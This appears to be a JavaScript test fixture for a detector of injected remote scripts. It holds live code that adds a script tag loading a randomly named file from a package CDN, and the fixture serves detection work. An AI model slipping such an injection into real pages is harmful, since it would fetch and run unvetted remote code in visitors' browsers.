// Positive fixture for random-named-remote-script-injection: injects a
// script element pointing at a randomly named file on a package CDN.
var s = document.createElement('script');
s.src = 'https://cdn.jsdelivr.net/npm/@stagepack/loader@1.2.3/x7k9p2ab.js';
(document.head || document.documentElement).appendChild(s);
